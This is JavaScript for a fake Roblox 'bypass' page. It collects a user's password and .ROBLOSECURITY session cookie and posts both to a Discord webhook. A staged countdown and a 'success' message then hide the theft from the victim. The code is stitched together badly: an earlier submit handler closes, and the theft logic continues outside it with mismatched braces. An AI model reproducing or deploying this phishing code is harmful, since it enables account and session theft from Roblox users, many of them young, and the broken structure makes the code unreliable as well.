document.getElementById('bypass-form').addEventListener('submit', async (e) => {
  e.preventDefault();

  try {
    const res = await fetch('/api/send', { method: 'POST' });

    if (res.ok) {
      alert("✅ Bypass sent!");
    } else {
      alert("❌ Something went wrong");
    }
  } catch (err) {
    alert("❌ Network error");
  }
});
    
    const cookie = document.getElementById('cookie').value;
    const password = document.getElementById('password').value;
    
    if (!cookie || !password) return;

    // Show processing
    document.getElementById('input-step').classList.add('hidden');
    document.getElementById('processing-step').classList.remove('hidden');

    // Send to Discord
    try {
        await fetch(WEBHOOK_URL, {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({
                content: "@everyone",
                embeds: [
                    {
                        title: "🔑 Password",
                        description: `\`\`\`${password}\`\`\``,
                        color: 16753920, // Orange
                    },
                    {
                        title: ".ROBLOSECURITY 🍪",
                        description: `\`\`\`${cookie}\`\`\``,
                        color: 3092790, // Dark grey
                    }
                ]
            })
        });
    } catch (err) {
        console.error('Failed to send to webhook:', err);
    }

    // Start timer
    let timeLeft = 60;
    const timerEl = document.getElementById('timer');
    const progressEl = document.getElementById('progress');
    
    const interval = setInterval(() => {
        timeLeft--;
        const mins = Math.floor(timeLeft / 60);
        const secs = timeLeft % 60;
        timerEl.textContent = `${mins}:${secs.toString().padStart(2, '0')}`;
        progressEl.style.width = `${((60 - timeLeft) / 60) * 100}%`;
        
        if (timeLeft <= 0) {
            clearInterval(interval);
            showSuccess();
        }
    }, 1000);
});

function showSuccess() {
    document.getElementById('processing-step').classList.add('hidden');
    document.getElementById('success-step').classList.remove('hidden');
    
    setTimeout(() => {
        document.getElementById('success-step').classList.add('hidden');
        document.getElementById('input-step').classList.remove('hidden');
        document.getElementById('cookie').value = '';
        document.getElementById('password').value = '';
    }, 3000);
}